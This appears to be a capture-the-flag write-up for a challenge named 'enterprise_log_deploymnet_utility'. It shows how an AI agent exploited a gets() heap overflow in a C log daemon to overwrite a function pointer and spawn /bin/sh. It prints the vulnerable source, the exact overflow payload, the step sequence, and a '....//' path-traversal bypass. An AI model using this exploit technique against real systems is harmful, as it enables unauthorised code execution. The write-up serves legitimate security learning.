# Write-up: `enterprise_log_deploymnet_utility` — "Enterprise Log Deployment Utility"

**Achievement:** `enterprise_log_deploymnet_utility` (gold: 100 — the name's typo is the organizer's own)
**Description:** *Explore the secret of the Enterprise Log Deployment Utility!*
**Unlock rate at solve time:** 2.30%
**Flag location:** `/app/flag-<id>.txt` inside the daemon container, read through the shell spawned by the overflow.

## Summary

The Log Viewer's second surface is the **Deploy Console** — a `/deploy` WebSocket that the webapp bridges byte-for-byte to a fresh **C daemon** process (one jail per connection, on a separate k8s service). The daemon is an 8-slot in-memory log registry whose `edit_log()` uses **`gets()`** — an unbounded read into `content[64]` that runs straight into an adjacent **function pointer** (`LogEntry.handler`), which `view_log()` then calls. The daemon binary even ships with a built-in `diagnostic_shell_handler()` that calls `system("/bin/sh")`. **Overflow the content, point `handler` at the shell handler (non-PIE, fixed address), View → shell**; the flag file sits in the container at `/app/flag-*.txt`.

```
hkcert26{…REDACTED…}
```

("Easy Buffer Overflow Attack" — again, the flag names the intended vuln.)

## Step-by-step process

### 1. Reaching the daemon

The viewer page hosts a "Deploy Console": a WebSocket to `/deploy` speaking raw bytes (line-based, `\xNN`-escapable — the page JS documents the encoding). With the webview session cookie, a Python `websockets` client gets the daemon menu:

```
========================================
   Enterprise Log Deployment Utility
========================================
1. Create Log
2. View Log
3. Edit Log Content
4. Delete Log
5. Exit
```

Recon on the flows: Create (title, content → slot 0-7), View (prints title/content **+ `[INFO] Log Output executed.`**), Edit (content only), Delete. Non-numeric menu input ("Invalid choice.") **exits**; numeric out-of-range loops — classic `scanf("%d") != 1`. Long titles desync the stream (`fgets` truncation) — early evidence of C stdio handling.

### 2. The source (via the LFI from `leaky_logs`)

The 2026-09-26 development log says the daemon's **complete raw source was uploaded for code review** at `code-review/log-deploy.c` (+ the binary `log-deploy`) — readable with the `....//` LFI bypass from the previous challenge. The source hands over everything:

```c
typedef struct {
    char title[32];
    char content[64];        // offset 32
    void (*handler)(void);   // offset 96  <- target
} LogEntry;

void diagnostic_shell_handler(void) {          // built-in shell gadget
    printf("[!] Diagnostic mode triggered! Spawning shell...\n");
    system("/bin/sh");
}

void edit_log() {
    ...
    gets(log_database[index]->content);        // <- UNBOUNDED overflow
}

void view_log() {
    ...
    log_database[index]->handler();            // <- calls the overwritten pointer
}
```

### 3. The exploit conditions

The binary (`code-review/log-deploy`, fetched base64 via the reader — the app comments it's non-UTF-8 and encodes it):

```
ELF 64-bit LSB executable, x86-64, ... not stripped     # ET_EXEC — NON-PIE
00000000004012d0 T diagnostic_shell_handler              # fixed address
```

No PIE → the gadget address is fixed across processes; no canary check on `gets()` (it can't check — `gets` is unbounded by design; the overwrite is data-only, no return address involved, so stack canaries are irrelevant anyway).

### 4. The exploit

`content` sits 64 bytes before `handler` in the same heap chunk (`malloc(sizeof(LogEntry))`), so the edit payload is:

```
"A" * 64  +  p64(0x4012d0)        # \xd0\x12\x40\x00\x00\x00\x00\x00 (no 0x0a — gets-safe)
```

Flow (one connection, one fresh daemon):

```
1 (create) → title "x", content "y"
3 (edit)   → index 0, payload = 64×"A" + p64(0x4012d0)   # gets() smashes handler
2 (view)   → index 0
   -> Title/Content printed
   -> handler() == diagnostic_shell_handler()
   -> [!] Diagnostic mode triggered! Spawning shell...
   -> uid=1000(ubuntu) — interactive /bin/sh over the WebSocket
```

Shell output confirmed the environment (`hostname: app`, `uid=1000(ubuntu)`), and `find` located **`/app/flag-<id>.txt`**. A second run of the same exploit `cat`'d it:

```
hkcert26{…REDACTED…}
```

### 5. Verification

Submitted via `SubmitFlag` RPC → **`UNLOCKED`** for `enterprise_log_deploymnet_utility`; 100 gold claimed.

## AI workflow and human verification notes

- AI did the full chain: daemon menu recon (flows, stdio tells, desync bisection), source retrieval (LFI), binary download + symbol/address extraction (`file`/`nm`), payload construction, and the two live exploit runs over the WebSocket bridge.
- **Verification:** the exploit's success is self-evident from the daemon's own output (the `[!] Diagnostic mode triggered!` banner from the gadget itself, then `uid=` from the spawned shell); the flag was read verbatim from the challenge's own flag file, and the game server's `UNLOCKED` is the final oracle.
- Note the two challenges compose: the LFI (`leaky_logs`) is the intended way to obtain the daemon source, and the source is the intended way to find the overflow. The `/app` directory in the daemon container holds only the binary (`run`) and the flag file — the secret is reachable *only* through the shell.
